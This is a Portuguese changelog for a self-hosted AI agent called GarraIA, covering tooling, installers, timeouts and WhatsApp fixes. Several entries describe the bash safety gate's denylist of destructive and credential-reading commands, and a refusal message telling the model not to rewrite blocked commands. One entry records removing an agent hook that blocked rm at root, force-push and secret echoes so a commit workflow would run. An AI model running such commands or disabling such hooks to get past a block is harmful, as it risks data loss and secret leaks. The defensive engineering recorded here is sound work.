- **`cli_inspect` reporta gateway e MCP como estado declarado, não mais `unknown` (#1712).** O relatório passa a distinguir "nada configurado" (`not_configured`) de "configurado, saúde não observável da CLI" (`declared`): a fonte é a configuração que o processo já carregou (`config.yml` + `mcp.json`, a mesma visão mesclada que o boot do gateway conecta), e o campo `live_verification: unavailable_from_cli` deixa explícito que a CLI não fala com o gateway nem sobe servidores MCP. Servidores entram só com nome, transporte e habilitado — `env`, `args` e `url` (que podem conter credencial) nunca são projetados — e a lista é limitada a 16 entradas com `has_more`.
- **Documentação do `cli_inspect` alinhada ao contrato entregue (#1712).** `docs/cli-runtime-inspection.md` descrevia apenas a primeira fatia: dizia que `gateway`/`mcp_servers` eram `unknown`, omitia o bloco `tool_effects` e listava como follow-up a verificação multi-provedor e o alinhamento com as superfícies de status — tudo já entregue em #1889, #1890, #1891, #1892 e #1893. O documento passa a declarar as três classes de evidência (observado, declarado, não verificado), o contrato de cada bloco com seus campos e limites (16 por página, 16 servidores MCP, `has_more`), o `registered_total` × `count` e o envelope de segurança. Sem mudança de código.
- **`/status`, `/tools` e `cli_inspect` passam a ler a MESMA fonte do inventario
  de ferramentas (#1712, fatia 5).** O `/status` contava
  `AgentRuntime::list_tool_info()` — toda tool registrada — e chamava o total de
  "ferramentas"; a tool `cli_inspect` reportava so o que o portao do turno
  liberou. Os dois numeros pareciam discordar, e o painel `/tools` se chamava
  "Ferramentas disponiveis" listando o que estava apenas REGISTRADO. Agora um
  coletor comum (`AgentRuntime::visao_das_ferramentas`, em
  `garraia-agents/src/ferramentas_visiveis.rs`) produz inventario + origem +
  disponibilidade operacional + liberacao observada, e as duas projecoes o
  consomem: a de interface mostra as registradas e diz que a liberacao e por
  turno (o portao da CLI depende do texto do pedido, entao nao ha "liberado"
  honesto fora de um turno); a do modelo continua fail-closed, omitindo o que o
  portao nega. `/tools` passa a marcar a ferramenta registrada mas indisponivel
  com o codigo do motivo, e o relatorio do `cli_inspect` ganha
  `registered_total` ao lado de `count`. Nenhuma permissao mudou: o conjunto que
  o modelo enxerga e o mesmo que o despacho libera.
- **Release executa os AppImages Linux antes de publicar (#1818).** A rc2 saiu
  verde sem que o AppImage do desktop publicado tivesse sido aberto uma vez. O
  job novo `smoke-appimages-linux` (e o `smoke-linux-appimage-real` do
  `desktop.yml`, na PR) roda `scripts/release/smoke-appimages-linux.sh` sobre
  os arquivos que vao para a release: o desktop sob Xvfb, sem Node no PATH,
  com o sidecar em `/api/health` na versao certa, a ponte do WhatsApp no Node
  privado, a janela do assistente aberta e o sidecar morrendo com o app; a CLI
  com `--version`, sem argumento saindo sozinha e o duplo clique abrindo
  terminal. Com o desktop presente, uma falha bloqueia o release.
- **Auditoria JSONL do `never-confirm` cobre `run_tests` e `device_execute`
  (#1858).** Alem do `bash`, as suites e as acoes de hardware executadas sem
  pedido de confirmacao viram linha em `<data_dir>/audit/never-confirm.jsonl`
  (no `garra chat` e no gateway). O `device_execute` grava dispositivo,
  capability e risco, nunca os `args`. O append agora espera a escrita
  (`flush`) antes de voltar: sem isso, o `tokio::fs::File` podia gravar a
  linha depois do retorno e fora de ordem com o registro seguinte.
- **Recusa da tool `bash` diz ao modelo qual padrao casou (#1861, criterio 3).**
  O bloqueio da denylist devolvia so "padrao perigoso detectado", e na sessao
  que originou a #1861 o modelo recebeu ~13 recusas seguidas sem saber por que,
  em loop. A mensagem agora nomeia o padrao estatico que casou (texto fixo do
  `DENY_LIST`, nunca um trecho do comando, que pode levar segredo), explica que
  o gate le o texto literal inclusive dentro de aspas, heredoc e comentario, e
  aponta o `file_write` para quem so esta citando o texto, pedindo
  explicitamente que o comando nao seja reescrito para escapar do bloqueio. A
  recusa fail-closed do tier de confirmacao tambem nomeia o padrao. Nenhuma
  decisao do gate mudou: o que bloqueava continua bloqueando.
- **Aviso de transporte em bind exposto servido em HTTP em claro (#1907):** bind nao-loopback **com** credencial passa pela recusa do #1261 e, sem TLS, deixava o boot silencioso — enquanto a credencial (`Authorization: Bearer`), os tokens de sessao e o corpo de `/api/*` atravessavam a rede sem cifra. `serve_plain` agora consulta `garraia_config::bind::aviso_de_transporte` (função pura, tabela de teste) e emite um `WARNING` em todo boot de socket alcançável pela rede, nomeando o risco e as três saídas (TLS nativo com `--features tls`, proxy TLS no mesmo host com bind loopback, ou hop confiável fim a fim). Avisa em vez de recusar para preservar composicoes existentes: o `docker-compose.yml:19` publica HTTP em claro, sem proxy TLS incluido; o operador pode adicionar terminacao TLS externa; o degrau de recusa do "TLS obrigatório" fica registrado no ROADMAP §5.1 com o motivo. Instalação default (loopback) não muda uma linha de log.
- **`repo_search` diz onde olhou quando nao acha nada (#1909).** O resultado
  vazio era so "No matches found.", sem separar "nao existe" de "olhei em
  outro lugar" — no dogfood do Telegram a busca rodou no workspace da sessao
  enquanto o assunto era outro worktree. Agora a resposta nomeia o escopo
  (o diretorio de trabalho da sessao, ou o do processo quando a sessao nao
  tem um) e avisa que so ele foi olhado; o caminho da sessao nao entra na
  mensagem. E um `working_dir` que nao existe ou nao e diretorio vira erro
  proprio, em vez de "Search failed (rg: No such file or directory, ...)". O mesmo
  vale para o fallback de `grep`: uma busca que sai com erro e sem nenhuma
  linha deixa de ser lida como resultado vazio.
- **`git_diff` (`operation: "status"`) nomeia a revisao exata do checkout
  (#1909).** O status dizia o ramo e os arquivos modificados, mas nao QUAL
  commit: num worktree de revisao, "Branch: main" nao distingue duas arvores, e
  o fluxo remoto de revisao ficava sem identidade de checkout — no dogfood do
  Telegram o agente ofereceu revisar um worktree e nao havia como saber que
  revisao seria lida. Agora a resposta traz `Revisão: <SHA completo do HEAD>`
  logo depois do ramo, lida no MESMO diretorio do `status` (o `working_dir` da
  sessao), e a revisao so aparece se a forma for de SHA — texto de erro do git
  nunca vira revisao. Repositorio ainda sem commit nao derruba a tool: a linha
  diz que a revisao esta indisponivel e o resto do estado continua na resposta.
- **Testes de turnos sobrepostos provam que um "sim" consome o pedido pendente uma vez so (#1912).** Uma barreira no provider faz os dois turnos resolverem a pendencia antes de qualquer tool rodar, nos caminhos batch, streaming e fallback para batch; chats distintos nao se consomem. So testes, sem mudanca de producao. Nao cobre paralelismo entre threads nem o transporte Telegram/MCP.
- **Testes de expiracao e isolamento de aprovacao (#1912).** A suite do runtime verifica expiracao e coexistencia de pedidos em sessoes distintas nos caminhos batch, streaming e fallback, sem habilitar execucao remota. Cobertura parcial: nao substitui testes de transporte Telegram/MCP nem o vinculo de workspace/id da chamada.
- **`jsonwebtoken` sobe de 11.1 para 12.0 (#1925).** A 12 recusa chave HMAC
  vazia ja na construcao (`EncodingKey`/`DecodingKey::from_secret` passam a
  devolver `Result`), rejeita extensoes `crit` desconhecidas e fecha o resto da
  confusao de tipo em `sub`/`iss`/`aud`. Os quatro pontos que montam chave a
  partir de segredo propagam o erro em vez de `unwrap`: `JwtIssuer::new` devolve
  `AuthError::Config` e o `mobile_auth` (extractor e emissao) responde o mesmo
  **503 fail-closed** de auth nao configurada. Nenhum caminho alcancavel muda
  hoje — o piso de 32 bytes do `AuthConfig` ja barrava segredo vazio antes.
- **O painel de capacidades do console admin mostra a camada que barrou (#1915).**
  O registro ja entregava `denied_by` e `denied_because` em cada linha negada
  (`GET /admin/api/capabilities?session_id=`), mas a tabela de Sessions >
  Capabilities so exibia o motivo em texto. Entrou a coluna `Denied by`, com a
  camada (modo da sessao, teto do principal ou os dois) e o motivo dentro dela;
  a linha carrega `data-denied-by` / `data-denied-because` para os testes. Um
  valor que o console nao conhece sai cru, sem traducao inventada. So
  exibicao: nenhum modo, teto, raiz ou jail foi alterado.
- **Os rotulos da coluna `Denied by` do console admin tem paridade testada (#1915).**
  Os mapas em JS que traduzem `denied_by` / `denied_because` duplicavam os
  codigos de `CamadaDaRecusa` / `MotivoDaPolitica` sem teste, entao um codigo
  novo sairia cru sem quebrar nada. Os dois enums ganham `TODOS` (com teste de
  exaustividade) e `tests/console_rotulos_da_recusa.rs` cobra a paridade nos
  dois sentidos. Os mapas passam a ser sem prototipo: um codigo como
  `constructor` sai cru em vez de virar funcao. So exibicao e teste.
- **Um predicado so decide se a chamada tem resultado observado (#1915).**
  `DesfechoDaChamada::resultado_observado()` (match exaustivo; hoje so
  `Cancelada` fica de fora) passa a ser a regra unica que o ledger de
  evidencia (`evidence_from_event`) e o historico de ferramentas da CLI
  consultam, em vez de cada um casar a variante `Cancelada`. Um desfecho
  "nao observado" futuro nao volta a virar falha registrada sem alguem
  decidir de que lado ele fica. O `success` da evidencia passa a sair do
  `outcome`, a mesma fonte que decide se ha evidencia. Comportamento
  inalterado; nenhum modo, teto, raiz ou jail mudou.
- **O teste de Capabilities do console fixa a propria sessao `search` (#1951,
  refs #1915).** As assercoes de `denied_by` em `admin-sessions.spec.ts` so
  rodavam se a primeira linha da tabela estivesse em `search`; outra sessao
  criada antes as desligava e o teste seguia verde. Agora o teste semeia uma
  sessao propria, acha a linha pelo `data-session-id` e afirma sem condicao;
  no CI, falha se nao conseguir semear. So teste.
- **A skill local `code-review` do harness vira `review-inline`, e o hook `PreToolUse` de Bash sai do `.claude/settings.json` (#1983).**
  `code-review` e o nome da skill embutida do Claude Code, a revisao com nivel
  de esforco que o `/ship` chama; a do projeto, um checklist curto, respondia no
  lugar dela. O `session-start.sh` deixa de gerar o nome e remove a copia que
  sobrou, e o `scripts/verify.sh` recusa a volta dele. O hook saiu porque, com
  ele versionado no projeto, o `/ship` recusa commit, push e a vigilia do PR:
  deixam de valer o bloqueio de `rm` na raiz ou no home, de force-push na main e
  de eco de segredo, e o `.claude/audit.log`. O script continua em
  `.claude/hooks/pre-tool-use.sh` para quem quiser liga-lo nas proprias
  configuracoes de usuario.

### Removed
- A documentação e os canais públicos foram alinhados ao escopo da edição aberta e auto-hospedada.

### Fixed
- **`garra chat`: chamada de ferramenta interrompida nao some mais do historico (#1708).** Um Ctrl+C ou o teto de tempo com a ferramenta ainda rodando, antes de qualquer texto, descartava o turno do historico em memoria: o resumo de evidencias so registra chamadas que terminaram, e o turno seguinte nao sabia que a ferramenta tinha comecado (o `--persist` ja gravava o mesmo registro como `interrupted`). Agora o registro da trilha conta como evidencia, e o turno seguinte recebe a chamada pareada como `[interrompido: sem resultado]` junto com o marcador de interrupcao. Novos testes pelo caminho do REPL cobrem isso e a recusa pelo portao de politica do runtime (o modo `ask` negando `file_write` chega como `ToolResult` de erro pareado pelo id, sem a ferramenta rodar). O cartao de timeout e a dica de cancelamento passam a usar o mesmo criterio, e deixam de dizer "historico intacto" nesse caso.
- CLI: histórico entre turnos passa a carregar chamadas e resultados de ferramenta de verdade (`ToolUse`/`ToolResult` pareados por id), em vez de só o texto final do assistant. Vale para a sessão em memória, para `--persist`/`--resume` e para o modo `GARRAIA_TOOL_HISTORY=structured|text|off` (#1708).
- O helper `detect_divergencia` passa a comparar a polaridade tipada de `AlegacaoOperacional` com o resultado do ledger, sem confundir a alegação com `EvidenceRef`; corpus de regressão e limites documentados em `docs/agent-evidence-evaluation-1709.md`.
- **CLI inspection reports effective permissions (#1712).** `cli_inspect` now uses the current turn's runtime gate, labels the tools it can actually call, and omits blocked tools. If the turn snapshot is unavailable, the tool list fails closed instead of exposing unverified capabilities.
- **`garra_capabilities` deixa de sumir nos modos com allowlist (#1712).** A consulta ao catalogo de funcionalidades da versao (R0: dado estatico embutido no binario, sem I/O nem rede) estava fora das allowlists dos seis modos nativos com `whitelist_mode` (`search`, `architect`, `debug`, `orchestrator`, `review`, `edit`), enquanto `garra_status` e `cli_inspect` estavam dentro. Nesses modos, inclusive o piso `search` do WhatsApp, a tool sumia sem aviso e o agente ficava sem a unica fonte estruturada para perguntas como "como o /model valida". Ela entra nas seis allowlists pelo mesmo precedente do #1347, e o teste que ja cobria `garra_status`/`cli_inspect` em todo modo nativo passa a cobri-la tambem, assim como a leitura da superficie remota. `denied` continua vencendo em modo customizado, e itens `operator_only` seguem retidos em turno restrito pela propria tool. A entrada do catalogo passa a declarar o escopo: so existe no agente do gateway e dos canais, nao no `garra chat`, que usa o `cli_inspect`.
- **Base de voz com limites, timeouts e sem gasto duplicado (#1754).** Os
  clientes Whisper, Chatterbox, Hibiki e LM Studio leem respostas com teto de
  tamanho (16 MiB de audio, 1 MiB de metadados), tem timeout de conexao e total
  e nao seguem redirect. O LM Studio so cai no `/api/v1/chat` quando a rota de
  fala nao existe (404/405/501): antes qualquer erro, inclusive timeout, gerava
  uma segunda sintese. O Whisper idem: timeout nao dispara uma segunda
  transcricao. `POST /api/stt` deixa de gravar o audio em arquivo temporario e
  limita o upload; `POST /api/tts` limita o texto e nao reflete a mensagem do
  provedor. O `VoicePipeline` usa diretorio proprio por chamada, limpo em todo
  caminho de erro, e o `ffmpeg` morre junto com a tarefa cancelada. O idioma
  `"default"` que o Telegram passa vira o idioma configurado nos tres TTS.
- **Testes do binario `garra` e clippy da CLI e do gateway verdes em host Windows (#1762).**
  O pacote `garraia` nao tem alvo lib, entao o job `Unit tests` nunca rodava os testes do
  binario fora do Linux, e no Windows 7 deles falhavam por premissa de plataforma: varreduras
  de fonte que procuram `"\n}\n"` num checkout CRLF, a dica de remocao esperada como `sudo rm`
  (no Windows e `Remove-Item`), caminho do bloco Termux do `doctor` comparado como texto com
  `/` e a mensagem da recusa do sandbox fora de Unix. O `clippy --all-targets` do Windows
  tambem acusava import e helpers de teste mortos, usados so por testes `cfg(unix)`. As
  correcoes ficam nos testes (normalizacao de fim de linha, expectativa por plataforma,
  `cfg(unix)` nos helpers), sem mudanca de comportamento; o leg Windows do `Unit tests` passa
  a rodar `cargo test -p garraia --bin garra` e o clippy de `garraia` e `garraia-gateway`.
- **Janelas de timeout que a #1778 deixou de fora (#1790).** Quatro bordas da
  janela de `timeouts.llm` fechadas:
  - **`garra chat --model <tag>`** (atalho do Ollama local): o provider que sai
    da sonda — instalado ou baixado com `-y` — recebe a janela da entrada
    `llm:` do modelo pedido (`provider: ollama` com aquele `model`, ou a
    entrada do Ollama), e nao mais so a global.
  - **`garra ask`**: quando a janela da config corta a chamada antes do
    `--timeout-secs`, o erro sai como `timeout` (exit 124), com a mensagem
    nomeando `timeouts.llm.default_secs` / `llm.<nome>.timeout_secs` — antes
    saia como `provider_error` (69), como se o provider estivesse quebrado.
    Vale tambem com a janela disparando no meio de uma resposta em streaming.
    O mesmo vale para o `garra_ask` do MCP. O aviso de "aumente a janela" deixa
    de aparecer em timeout de CONEXAO (10s fixos), que a janela nao resolve.
  - **Sonda do atalho e providers ativados em runtime** (`POST
    /api/providers`): a sonda sai de `cliente_llm` como todo cliente de
    provider (sem seguir redirect, regra 14) e nunca passa da janela; o
    provider ativado pelo Web Console, que ficava sem teto de resposta (sem
    `base_url`) ou com 30s fixos (com `base_url`, cliente pinado), passa a
    obedecer `llm.<tipo>.timeout_secs` / `timeouts.llm.default_secs`, ainda
    pinado e sem redirect.
  - **Cliente que nao monta deixa de degradar em silencio**: os builders de
    `garraia_agents::cliente_llm` devolvem o erro em vez de cair num cliente
    padrao (redirect ligado, sem janela). A CLI falha com a causa; o gateway
    loga e nao registra provider de LLM com policy errada.
- **Todo cliente HTTP do `garraia-agents` deixa de seguir redirect, e o retry do runtime passa a decidir pelo status (#1792).** Os clientes fora do caminho principal (embeddings Ollama/OpenAI/Cohere, llama.cpp, A2A e o Brave da `web_search`) usavam o default do reqwest, que segue ate 10 redirects — no mesmo host levando o bearer junto, e no Brave a chave em `X-Subscription-Token`, que o reqwest nao tira num redirect para outro host. Agora todos saem de `cliente_llm::cliente_padrao` (sem redirect, teto de conexao de 10s; a janela total continua vindo da config por `with_client`), inclusive o `embed_client` do gateway, que sobrescrevia o do provider. Os `::new()` de OpenAI/Anthropic/Ollama e os clientes do `openai-codex` perdem o reserva `Client::new()`/`unwrap_or_default()`, que voltava seguindo redirect se o builder falhasse: como nos builders da #1790, `cliente_padrao` devolve o erro de montagem, o gateway deixa de registrar o provider de embeddings (com o motivo no log) e os `::new()` infaliveis param com o motivo (backend TLS indisponivel, o mesmo caso em que o `Client::new()` ja parava). Embeddings, llama.cpp e A2A ganham o diagnostico de 3xx do caminho principal (#1779): `status=3xx, location=<redigido>; redirects desligados por seguranca - corrija <alvo>`, sem retry. No runtime, `is_retryable_error` le o status com `status_http_do_erro` e, havendo status de falha, so ele decide (429/502/503/529): um "4290 tokens", um "upstream" ou um `status=503` citado no corpo de um 400 nao fazem mais o turno insistir; o texto fica como fallback para erro sem status ou entregue com HTTP 200. `timeouts.embeddings.default_secs: 0` passa a significar "sem teto", como no LLM, em vez de falhar toda chamada em ~1ms.
- **Sondas da escolha de provider e subcomandos `garra mcp` obedecem
  `config.timeouts`; o default descartado deixa de cair em silencio (#1793).**
  `garra chat`, `garra --model <tag>` e `garra ask` sem `-p` perguntam a um
  Ollama/llama.cpp local se ele esta de pe antes de escolhe-lo — o
  `agent.default_provider` quando e local, e o Ollama no fim da autodeteccao —
  e essas duas sondas rodavam no cliente de inferencia: `timeouts.llm`
  (120s) ou `llm.<nome>.timeout_secs` (no Termux, dezenas de minutos). Um
  daemon que aceita a conexao e nao responde segurava a abertura do REPL pela
  janela inteira. As sondas passam a usar `timeouts.health.default_secs` (5s
  por padrao, piso de 1s, a mesma regra da sonda do STT no gateway). Quando o
  default configurado nao serve (sonda sem resposta, entrada ausente em
  `llm:`, tipo que a CLI nao escolhe, sem credencial), a escolha continua
  caindo na autodeteccao, agora com um `warn` que diz a chave e o motivo — o
  caso de um `default_provider` apontando para uma entrada `openai-codex`, que
  a CLI ignorava sem aviso, aparece por ai. E `garra mcp
  inspect|resources|prompts` usavam 30s fixos para falar com o servidor
  (`garra mcp list` mostrava esse 30 como se fosse o timeout dele): passam a
  usar o `timeout` da entrada ou `timeouts.mcp.default_secs` (60s), a mesma
  regra do boot do gateway, agora num lugar so
  (`McpServerConfig::timeout_efetivo`).
- **WhatsApp no modo "meu proprio numero": a conversa "Voce" agora conversa com
  o Garra (#1813).** O assistente do Desktop pedia para testar mandando um "oi"
  para o proprio numero, e essa mensagem (`from_me`) era descartada em silencio
  antes de qualquer politica: o primeiro teste nunca funcionava. A ponte marca
  `self_chat` quando o chat e a propria conta (por telefone ou LID), e o
  gateway aceita `from_me` so ali; o dono escrevendo a terceiros continua fora.
  O eco da resposta do proprio Garra nesse chat e barrado em duas camadas
  (ids enviados na ponte e no runner). A identidade e o numero da conta e passa
  pelo mesmo portao de admissao.
  Salvaguardas da revisao de seguranca: so o `remoteJid` decide a conversa
  "Voce" (o `remoteJidAlt` do Baileys 7 e o do remetente), encaminhada nao vira
  turno, as respostas ali levam uma marca invisivel que outro Garra na mesma
  conta reconhece, e um codigo de 6 digitos digitado ali nao vira pareamento.
- **WhatsApp: mensagem enviada durante o restart do gateway deixa de sumir
  (#1814).** O Baileys entrega o que ficou na fila do servidor com a ponte fora
  como `append`, e a ponte so aceitava `notify`: todo "oi" mandado enquanto o
  gateway reiniciava (inclusive o restart do fim do assistente do Desktop) era
  perdido sem log. Agora a mensagem de terceiro que chegou "offline" e
  respondida se tiver ate 10 minutos; as mais velhas viram descarte com motivo
  `offline_expired`, para o Garra nao acordar respondendo conversa antiga.
- **WhatsApp: nenhum descarte de mensagem e mais mudo (#1815).** Falha de
  decriptacao, mensagem offline vencida, enquete e outros conteudos sem texto
  viram um evento `dropped` da ponte; o gateway loga (`INFO`, so os quatro
  ultimos digitos) e conta como rejeicao (`decrypt_failed`, `offline_expired`,
  `unsupported_content`), visivel no Web Console e no `/api/diagnostics`.
  Audio e foto de terceiro em 1:1 tambem contam. Os eventos `log` e `error` da
  ponte (inclusive falha de envio da resposta) passam a ir para o log do
  gateway em vez de serem ignorados.
- **Desktop e `garraia start` com outro gateway na porta 3888 (#1816).** O
  Desktop conectava em silencio num gateway de outra instalacao (no teste da
  rc2, o servico 0.5.1 do systemd) e ainda subia o proprio sidecar, que rodava
  o boot inteiro (canais e a ponte do WhatsApp com a mesma sessao) so para
  morrer no bind, apagando o pidfile do outro. Agora o app detecta o gateway
  pelo `/api/health`, nao sobe outro, avisa a versao que esta atendendo e nao
  reinicia o que nao e dele; o `garraia start` recusa porta ocupada antes do
  boot e do pidfile (exit 69), dizendo se e um gateway GarraIA e qual. As notas
  da tela de modo do assistente, que ficavam escondidas, voltam a aparecer.
- **AppImage da CLI: duplo clique deixa de "nao fazer nada" (#1817).** O
  `garraia-linux-x86_64.AppImage` e o programa de terminal, mas o gerenciador
  de arquivos o executa sem terminal: o chat abria, lia fim de arquivo e saia
  sem mostrar nada. O `AppRun` virou um script: com argumentos ou num terminal
  continua o `garraia` direto; no duplo clique abre um emulador de terminal com
  ele, ou, sem nenhum, avisa por notificacao que e a versao de linha de comando
  e aponta o AppImage do desktop. `docs/installation.md` explica o que e cada
  AppImage, como por no PATH e o requisito de FUSE.
- WhatsApp vinculado: o diagnostico do gateway (`canais.whatsapp_linked.cadencia`, na tool `garra_diagnostics`) passa a contar as rajadas que estouraram o teto da conversa "Voce" na ultima hora (`rajadas_self_chat_ultima_hora`) e fica `degradado` quando ha alguma, com o proximo passo: e possivel sinal de outro aparelho ou bot da mesma conta respondendo ali, e o operador confere em WhatsApp > Aparelhos conectados. Uma rajada conta uma vez, nao uma por mensagem cortada (#1822).
- WhatsApp vinculado: a mensagem reentregue com o mesmo `id` no mesmo chat (o acumulado offline que a ponte repassa ao reconectar) deixa de virar um segundo turno e uma segunda resposta paga, e o canal passa a ter um teto global de 4 turnos simultaneos — a rajada da reconexao espera na fila em vez de abrir N chamadas ao provider de uma vez. Juntar varias mensagens do mesmo chat num turno so fica para a fatia seguinte (#1822).
- WhatsApp vinculado: as mensagens de um mesmo chat passam a rodar um turno de cada vez, na ordem de chegada. Antes, a rajada de um chat (o acumulado offline que a ponte repassa ao reconectar, ou alguem mandando varias mensagens seguidas) abria varios turnos ao mesmo tempo na mesma sessao, com corrida de historico e respostas fora de ordem. Chats diferentes seguem em paralelo, ate o teto global de 4 turnos. Cada mensagem ainda vira o proprio turno e a propria resposta; juntar varias num turno so segue em aberto (#1822).
- WhatsApp vinculado: o backlog da reconexao (`append` reentregue na ponte, agora marcado `backlog` no protocolo) vira UM lote e uma resposta so por chat (#1822). As mensagens offline acumuladas se juntam (textos concatenados na ordem de chegada) com uma janela de juncao de 500 ms antes do primeiro turno: N mensagens de backlog custam 1 chamada ao modelo, nao N. Mensagem ao vivo nunca se junta — continua um turno por mensagem. Comandos de barra (`/help` etc.), remetentes diferentes no grupo e parte que o filtro de injecao recusaria continuam um turno cada, e a ordem dos turnos segue a de chegada.
- WhatsApp vinculado: a conversa "Voce" (`self_chat`) passa a ter teto de cadencia proprio de 8 turnos por minuto, abaixo do teto do operador (que continua valendo quando for menor). A marca invisivel so evita o ping-pong entre duas instancias do Garra; outro bot da mesma conta respondendo ali (outro Baileys, o self-chat de outra ferramenta) agora e cortado em menos chamadas pagas. O diagnostico do gateway (`canais.whatsapp_linked.cadencia`) mostra o teto efetivo como `max_self_chat` (#1822).
- **O assistente do Desktop não grava mais na configuração de outra instalação
  sem perguntar (#1824).** Com um gateway GarraIA de fora do app na porta (um
  serviço do systemd, outra versão), os passos do assistente gravavam no
  `config.yml` dele: no teste da rc2, a persona trocou em silêncio o prompt de
  sistema de um bot do Telegram 0.5.1, e o modo "meu próprio número" podia abrir
  a admissão do WhatsApp dele. Agora a primeira tela pede uma confirmação
  explícita; provedor, persona e acesso recusam sem ela e, com ela, o app guarda
  uma cópia do `config.yml` em `backups/` antes de cada mudança. O pareamento do
  WhatsApp com um gateway de fora é recusado (abriria uma segunda conexão com a
  mesma conta), e o app não copia mais o config padrão para a pasta dele. Os
  Ajustes pedem a mesma confirmação.
- Gravar um campo do `config.yml` (`set_agent_system_prompt`, `set_channel_enabled`, `config set-routing`, `whatsapp access`) passa a editar so o trecho alterado: ordem das secoes, comentarios e chaves desconhecidas sao preservados; se a edicao cirurgica nao reproduzir a config nova, cai na regravacao inteira (#1825).
- Desktop: o assistente passa a detectar a outra instalacao tambem pela trava `gateway.lock` da pasta de config, e nao so pela porta na abertura (#1826). Com a trava segurada por um processo que nao e o sidecar do app (outra porta, servico que voltou depois, sidecar morto no bind), os passos que gravam pedem confirmacao, fazem backup e recusam o pareamento.
- Testes instaveis do CI: o do cliente whisper nao exige mais bytes lidos quando o timeout vence a requisicao, e o do Job Object passa a achar o neto pelo nome `ping.exe` em vez do primeiro filho do `cmd` (#1829).
- **O dogfood Linux volta a reprovar um passo que falhou (#1830).** O script
  `scripts/dogfood/linux-clean-install.sh` contava os passos que não passaram
  dentro de `{ … } | tee resumo.txt`, num subshell; o shell pai seguia com zero,
  e o job do gate de release ficava verde com `P9 FALHOU` no resumo (visto no
  dogfood da v0.5.2-rc4). Agora a contagem é feita no shell principal, o
  workflow confere o `resumo.json` por conta própria, e um job do CI roda o
  script de verdade sem Ollama e exige que ele reprove.
- Os jobs `Clippy Linting` e `Test (ubuntu-latest)` do CI passam a liberar espaco em disco do runner (mesma limpeza inline do job de cobertura) antes de compilar, evitando `No space left on device` intermitente (#1832).
- CI: o caso "env GARRAIA_VERSION vence --version" de `tests/install_sh/parse_args.sh` passa a exportar a variavel de verdade em vez de depender do ambiente temporario de uma chamada de funcao (`VAR=x parse_args ...`), cujo valor depois do retorno varia com a versao do bash. O job `Install.sh shellcheck` vinha falhando em todo PR com `GARRAIA_VERSION: unbound variable` desde 2026-11-10, sem mudanca no `install.sh` (#1846).
- **Gate de cobertura recuperado com rustc/cargo 1.100 (#1859).** O cargo 1.100.0 (estável desde 2026-11-12) mudou o layout do build-dir — os binários de teste saem em `debug/build/<crate>/<hash>/out/` — e o cargo-llvm-cov `0.6.x` (pin `^0.6` do ci.yml) procura os objetos no layout antigo: a base medida do lcov colapsou de 176.977 para 103.292 linhas (74,15 % → 32,68 %) e o piso de 70 % reprovava o job no `main`. O pin sobe para `^0.9` (0.9.1), que reproduz localmente (rustc 1.100.0) o relatório que o 0.6.24 produzia com rustc 1.99. Sem mudança de código de produção.
- **O safety gate para de bloquear comando que apenas CITA um literal perigoso (#1861).** O `DENY_LIST`/`CONFIRM_LIST` eram avaliados como substring solta sobre o comando inteiro: `echo 'nunca rode rm -rf /' > aviso.txt`, `printf '%s\n' '# mkfs'` e `grep -r "dd if=" docs/` recebiam hard-deny por carregar o literal dentro de string, heredoc ou comentário — e o modelo entrava em loop de negações porque o motivo não era acionável. Agora o gate modela a fronteira dado/código: o conteúdo de aspas (`'...'`, `"..."`, `$'...'`), corpo de heredoc e comentário vira espaço na forma avaliada; substituição que EXECUTA (`$(...)`, crase) fica de fora da máscara e continua gated, código embutido (`sh -c`, `eval` — o `eval` passa a ser re-avaliado como o `-c`) continua bloqueado, padrões-âncora de leitura de recurso (`/environ`, `os.environ`, WebClient, `Start-Process`) continuam rodando sobre o texto inteiro, e aspas sem par ou heredoc sem fechamento ficam fail-closed. A recusa (que #1864 já devolvia com o padrão casado) ganha a dica de adaptação por padrão, ligada nas duas mensagens de recusa do `bash` — ex.: `kill -9 <pid>` em fail-closed explica a política e aponta o caminho. `kill -9 -1` e `pkill -9` sobem para hard-deny; `kill <pid>` específico fica no tier de confirmação (fail-closed = BLOCK com motivo claro). `rm -rf '/etc'` passa a casar a regra token-aware do `rm` com o alvo sem aspas. Nenhum enfraquecimento: `rm -rf /`, `mkfs`, `dd`, fork bomb, `| sh`, `ssh root@` e o resto do denylist seguem hard-deny, cobertos por testes de regressão novos.
- **`install.sh` conclui o upgrade com o gateway rodando (#1862).** O instalador gravava com `cp` por cima do binário que o processo em execução tem mapeado e o kernel recusava com `Text file busy` (ETXTBSY) — exatamente no cenário mais comum, atualizar uma máquina com o serviço no ar. O binário novo agora é gravado num arquivo de estágio ao lado do destino (mesmo filesystem) e entra por `mv`/rename(2), que troca a entrada de diretório sem abrir o alvo para escrita; o processo rodando continua no inode antigo até reiniciar, e uma falha no meio não deixa mais lixo nem destino truncado. Detectando serviço ativo (unidade `garraia.service` no systemd — user primeiro, depois system; pgrep onde não há systemd), o bootstrap imprime o comando de restart CERTO para o layout (`systemctl --user restart garraia.service`, `sudo systemctl restart garraia.service`, ou `garraia stop && garraia start` só onde não há unidade — sob unit isso orfana o daemon) em vez de rodar o wizard e iniciar um segundo gateway sobre o serviço vivo. A documentação passa a dizer que a tag na URL do script não escolhe a versão instalada — para instalar um prerelease, fixe com `GARRAIA_VERSION=vX.Y.Z-rcN` (ou `--version <tag>`). Teste novo `tests/install_sh/upgrade_etxtbsy.sh` cobre o caminho de upgrade com um executável rodando (com controle negativo do ETXTBSY), a instalação limpa, o ramo sudo e o aviso de restart por tipo de unidade.
- **`install.ps1` conclui o upgrade com o `garraia.exe` rodando (#1865).** Paridade com o `install.sh` (#1862, regra 16): o instalador fazia `Copy-Item -Force` por cima do executavel em uso e o Windows recusava, abortando o upgrade mais comum (gateway no ar). Agora o binario novo e estagiado ao lado do destino, o `garraia.exe` em execucao e renomeado para `garraia.exe.old-<pid>` (o Windows permite renomear uma imagem rodando, so nao sobrescrever nem apagar) e o novo entra por rename; falha em qualquer passo desfaz o anterior, sem destino ausente nem estagio esquecido. O `.old-<pid>` que fica enquanto o gateway antigo roda e varrido na instalacao seguinte, e o `garraia.old` do `garraia update --rollback` nunca e tocado. Detectando um processo `garraia` vivo, o bootstrap imprime `garraia stop; garraia start` em vez de rodar o wizard e iniciar um segundo gateway, com o mesmo kill-switch `GARRAIA_SKIP_RUNNING_GATEWAY_NOTICE=1` do lado Linux. Suite nova `tests/install_ps1/upgrade_in_use.ps1` (controle negativo da recusa do Windows, falhas injetadas em cada rename, varredura do aside e o ramo do aviso).
